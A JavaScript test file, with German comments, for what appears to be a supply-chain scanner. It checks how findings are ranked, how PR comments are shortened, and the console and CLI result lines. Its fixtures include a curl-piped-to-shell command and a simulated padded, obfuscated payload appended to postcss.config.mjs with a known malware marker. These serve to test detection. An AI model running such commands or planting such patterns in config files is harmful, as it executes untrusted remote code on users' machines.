// Ausgabe für Menschen: das Schlimmste zuerst, am Ende ein Fazit, derselbe Auszug nicht fünfmal.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import os from 'node:os';
import path from 'node:path';
import { kappe } from '../bin/action.mjs';
import { pruefeLokal } from '../lib/pruefung.mjs';
import { toConsole } from '../lib/bericht/konsole.mjs';
import { toMarkdown } from '../lib/bericht/markdown.mjs';
import { fuellung, pseudoBlob } from './hilfen.mjs';

const BIN = fileURLToPath(new URL('../bin/schleuse.mjs', import.meta.url));
const d = (pfad, text) => ({ pfad, bytes: Buffer.from(text) });
const WARN = 'curl -s https://pakete.example/x | sh\n';
const BLOCK = 'export default {};' + fuellung(507) + "global['!']='8-270-2';" + pseudoBlob(3000) + '\n';

test('block steht vor warn und info, auch wenn die Datei zuletzt kommt; gleiche Stufen behalten ihre Reihenfolge', async () => {
  const r = await pruefeLokal([d('w/b.sh', WARN), d('w/a.sh', WARN), d('docs/x.md', WARN), d('z/postcss.config.mjs', BLOCK)]);
  assert.deepEqual(r.befunde.map((b) => b.stufe), ['block', 'block', 'warn', 'warn', 'info']);
  assert.deepEqual(r.befunde.filter((b) => b.stufe === 'warn').map((b) => b.datei), ['w/b.sh', 'w/a.sh']);
});

test('Gekürzter PR-Kommentar: Viele Warnungen schieben den block nicht hinaus', async () => {
  const viele = Array.from({ length: 400 }, (_, i) => d(`werkzeuge/${'x'.repeat(80)}-${i}.sh`, WARN));
  const kommentar = kappe(toMarkdown(await pruefeLokal([...viele, d('z/postcss.config.mjs', BLOCK)])), 60_000);
  assert.match(kommentar, /… shortened\./);
  assert.ok(kommentar.includes('| 🟥 block | `appended/padding` | `z/postcss.config.mjs:1` |'));
});

test('Konsole: Fazit am Ende, passend zur Schwelle; ohne Befund bleibt der bisherige Satz', async () => {
  const letzte = async (dateien, eingaben) => toConsole(await pruefeLokal(dateien, { eingaben }), { farben: false }).split('\n').at(-1);
  assert.equal(await letzte([d('w/a.sh', WARN), d('a/postcss.config.mjs', BLOCK), d('b/postcss.config.mjs', BLOCK)]), '  Result: NOT passed. 4 findings at block in 2 files. Read them before anyone merges, checks out or runs this.');
  assert.equal(await letzte([d('w/a.sh', WARN)]), '  Result: passed, nothing at block. What is listed above is still worth a look.');
  assert.equal(await letzte([d('w/a.sh', WARN)], { failOn: 'warn' }), '  Result: NOT passed. 1 finding at warn or higher in 1 file. Read it before anyone merges, checks out or runs this.');
  assert.match(await letzte([d('a.js', 'const a = 1;\n')]), /^ {2}Nothing suspicious\./);
});

test('Konsole: derselbe Auszug zur selben Stelle steht nur einmal da', async () => {
  const zeile = "global['!']='8-270-2';/* rmcej%otb% */\n"; // zwei Marker und das Versions-Tag in einer Zeile
  const text = toConsole(await pruefeLokal([d('a.js', zeile), d('b.js', zeile)]), { farben: false });
  assert.equal(text.match(/BLOCK marker\//g).length, 4);
  assert.equal(text.match(/› global/g).length, 2, 'einmal je Datei');
});

test('CLI: Fazit und Exit-Code sagen dasselbe', () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'schleuse-t-'));
  try {
    for (const o of ['.git', 'w']) mkdirSync(path.join(dir, o));
    writeFileSync(path.join(dir, 'w/a.sh'), WARN);
    for (const [mehr, code, fazit] of [[[], 0, /Result: passed, nothing at block/], [['--fail-on', 'warn'], 1, /Result: NOT passed\. 1 finding at warn or higher/]]) {
      const r = spawnSync(process.execPath, [BIN, 'files', 'w/a.sh', ...mehr], { cwd: dir, encoding: 'utf8' });
      assert.equal(r.status, code);
      assert.match(r.stdout, fazit);
    }
  } finally { rmSync(dir, { recursive: true, force: true }); }
});
